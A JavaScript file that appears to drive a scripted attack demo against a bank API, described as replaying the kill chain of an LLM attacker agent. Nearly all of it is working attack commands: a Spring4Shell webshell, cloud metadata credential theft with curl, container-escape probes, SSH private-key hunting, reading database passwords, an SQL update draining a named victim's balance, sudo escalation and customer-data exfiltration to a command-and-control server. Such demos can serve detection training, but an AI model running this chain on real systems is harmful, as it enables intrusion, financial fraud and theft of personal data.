// Deterministic fallback attacker. Runs the exact same kill chain as the LLM
// agent, in a fixed order, with no API key required — so a live demo never
// depends on model latency or an LLM detour. Selected via `--scripted` or
// automatically when ANTHROPIC_API_KEY is unset.

import {
  report,
  probeTarget,
  runWebshell,
  exploitSpring4shell,
  exfiltrateCustomerDb,
  enumerateCloudIam,
} from "./tools.js";
import { DB, VICTIM, TARGET_URL, C2_URL } from "./config.js";

const APP_PROPS = "/usr/local/tomcat/webapps/ROOT/WEB-INF/classes/application.properties";

export async function runScripted() {
  console.log(`\x1b[1;35m[sirius]\x1b[0m scripted attacker online — target ${TARGET_URL}, C2 ${C2_URL}\n`);

  // 1. Recon
  report("Recon (T1595)", "Fingerprinting the bank API");
  console.log("   health:", JSON.stringify(await probeTarget("/api/health")));
  console.log("   profile:", JSON.stringify(await probeTarget("/api/profile")));

  // 2. Initial access — Spring4Shell
  report("Initial Access (T1190)", "Exploiting Spring4Shell (CVE-2022-22965) -> JSP webshell");
  const ex = await exploitSpring4shell();
  if (!ex.live) {
    console.error("   [!] webshell did not come up — aborting.");
    process.exitCode = 1;
    return;
  }
  console.log(`   webshell live at ${ex.webshellUrl} (running as ${ex.whoami})`);

  // 3. Execution
  report("Execution (T1059)", "Running commands through the webshell");
  console.log("   id:", (await runWebshell("id")).output);
  console.log("   uname:", (await runWebshell("uname -a")).output);

  // Helper: run a webshell command and print a labeled, indented result.
  const show = async (label, cmd) => {
    const { output } = await runWebshell(cmd);
    const body = output ? (output.includes("\n") ? "\n   " + output.replace(/\n/g, "\n   ") : " " + output) : " (no output)";
    console.log(`   ${label}:${body}`);
  };

  // 3b. Discovery — fresh foothold, attacker doesn't know the environment yet.
  report("Discovery (T1082/T1057/T1016/T1083)", "Enumerating the compromised container");
  await show("whoami", "whoami");
  await show("hostname", "hostname");
  await show("os", "cat /etc/os-release 2>/dev/null | head -2");
  await show("local users", "cat /etc/passwd");
  await show("processes", "ps -ef 2>/dev/null || ps aux 2>/dev/null");
  await show("interfaces", "ip -br a 2>/dev/null || ifconfig 2>/dev/null");
  await show("listening ports", "ss -tunlp 2>/dev/null || netstat -tunlp 2>/dev/null");
  await show("env (may leak secrets)", "env");
  await show("sudo rights", "sudo -n -l 2>&1");
  await show("k8s serviceaccount", "ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>&1; head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null");

  // 3c. Cloud credential theft — hit the EC2/EKS instance metadata service.
  report("Credential Access — Cloud IMDS (T1552.005)", "Trying to steal cloud credentials from 169.254.169.254");
  const imds =
    'TOKEN=$(curl -s -m 3 -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 300"); ' +
    'echo "IMDSv2 token: ${TOKEN:+acquired}"; ' +
    'ROLE=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1); ' +
    'echo "role: $ROLE"; ' +
    'curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>&1';
  await show("imds", imds);

  // 3c-2. Cloud discovery — enumerate IAM with the stolen instance role.
  // Installs the AWS CLI on the compromised host (tomcat sudo foothold) and runs
  // sts/iam calls; the CLI auto-loads the instance role from IMDS. A least-priv
  // role returns AccessDenied — still real, CloudTrail-logged recon (cloud-security
  // signal). MITRE T1580 / T1087.004 / T1069.003.
  report("Cloud Discovery — IAM enumeration (T1580/T1087.004/T1069.003)", "Enumerating IAM roles/policies with the stolen instance role");
  const iam = await enumerateCloudIam();
  for (const [label, out] of Object.entries(iam)) {
    const body = out ? (out.includes("\n") ? "\n   " + out.replace(/\n/g, "\n   ") : " " + out) : " (no output)";
    console.log(`   ${label}:${body}`);
  }

  // 3d. Container escape reconnaissance.
  report("Container Escape recon (T1611)", "Probing for a way out of the container onto the node");
  await show("container check", "cat /proc/1/cgroup 2>&1 | head -3");
  await show("effective caps", "grep -i capeff /proc/self/status 2>&1");
  await show("exposed sockets", "ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>&1");
  await show("host mounts", "mount 2>/dev/null | grep -Ei 'docker|kubelet|host' | head; ls -la /host 2>&1 | head -3");
  await show("host disks", "fdisk -l 2>&1 | head -5");
  await show("nsenter escape attempt", "nsenter --target 1 --mount --uts --ipc --net --pid -- id 2>&1 | head -2");

  // 3e. SSH key hunting.
  report("Credential Access — SSH keys (T1552.004)", "Hunting for SSH private keys / known hosts");
  await show("find private keys", "find / -maxdepth 5 \\( -name id_rsa -o -name id_ed25519 -o -name '*.pem' \\) 2>/dev/null | head");
  await show("user ssh", "cat ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.ssh/known_hosts ~/.ssh/authorized_keys 2>&1 | head");
  await show("root ssh (via sudo)", "sudo cat /root/.ssh/id_rsa 2>&1 | head; sudo ls -la /root/.ssh 2>&1");
  await show("host keys (via sudo)", "sudo cat /etc/ssh/ssh_host_ed25519_key 2>&1 | head -2");

  // 4. Credential access
  report("Credential Access (T1552.001)", "Reading DB credentials from the app config");
  console.log("  ", (await runWebshell(`cat ${APP_PROPS}`)).output.replace(/\n/g, "\n   "));

  // 5. Impact — drain the victim
  // NOTE: the webshell runs each command through `/bin/sh -c`, which expands `$$`
  // to the shell PID — so Postgres dollar-quoting ($$victim$$) becomes
  // "<pid>victim<pid>" and the UPDATE matches nothing. Single-quote the value
  // instead; single quotes are literal inside the double-quoted `-c "..."` arg.
  report("Impact (T1565.001)", `Draining ${VICTIM}'s balance to $0 via a DB write from the web tier`);
  const drain =
    `PGPASSWORD=${DB.password} psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ` +
    `-c "UPDATE customers SET balance=0 WHERE username='${VICTIM}'"`;
  console.log("   psql:", (await runWebshell(drain)).output);
  const bal =
    `PGPASSWORD=${DB.password} psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ` +
    `-t -A -c "SELECT username||' balance='||balance FROM customers WHERE username='${VICTIM}'"`;
  console.log("   verify:", (await runWebshell(bal)).output);

  // 6. Privilege escalation
  report("Privilege Escalation (T1548.003)", "tomcat -> root via passwordless sudo");
  console.log("   sudo id:", (await runWebshell("sudo id")).output);

  // 7 & 8. Collection + exfiltration
  report("Collection + Exfiltration (T1005, T1041)", "Dumping customer PII and shipping it to C2");
  const { loot } = await exfiltrateCustomerDb();
  console.log("   exfiltrated customers table:\n   " + loot.replace(/\n/g, "\n   "));

  console.log(`\n\x1b[1;35m[sirius]\x1b[0m Engagement complete — ${VICTIM} drained, customer PII exfiltrated to C2.`);
}
